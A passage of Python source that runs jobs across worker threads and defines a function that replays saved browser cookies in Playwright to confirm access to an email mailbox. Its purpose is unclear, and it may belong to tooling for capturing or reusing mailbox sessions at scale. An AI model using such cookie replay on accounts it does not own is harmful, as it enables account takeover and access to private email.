                                      "storage_state": None, "files": {},
                                      "detail": "worker died: %s: %s"
                                                % (type(exc).__name__, exc)}
                        done[0] += 1

    chunk = max(1, (total + workers - 1) // workers)
    threads = []
    for w in range(workers):
        lo = w * chunk
        if lo >= total:
            break
        th = threading.Thread(target=_work, args=(lo, lo + chunk), daemon=True)
        th.start()
        threads.append(th)
    for th in threads:
        th.join()
    t("STEP", "run end: %d result(s)" % len([r for r in results if r]))
    return [r for r in results if r]


def test_session(storage_state, mode="block", trace=None):
    """Re-inject a saved session and prove it. (ok, detail)."""
    if sync_playwright is None:
        return False, "playwright is not installed"
    cookies = (storage_state or {}).get("cookies") or []
    if not cookies:
        return False, "that file carries no cookies"

    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    t("STEP", "%d cookie(s) loaded" % len(cookies))
    try:
        with sync_playwright() as pw:
            browser = _launch(pw)
            ctx = _context(browser, mode)
            try:
                ctx.add_cookies(cookies)
                page = ctx.new_page()
                return _confirm_mailbox(page, t, 25)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        return False, "%s: %s" % (type(exc).__name__, exc)
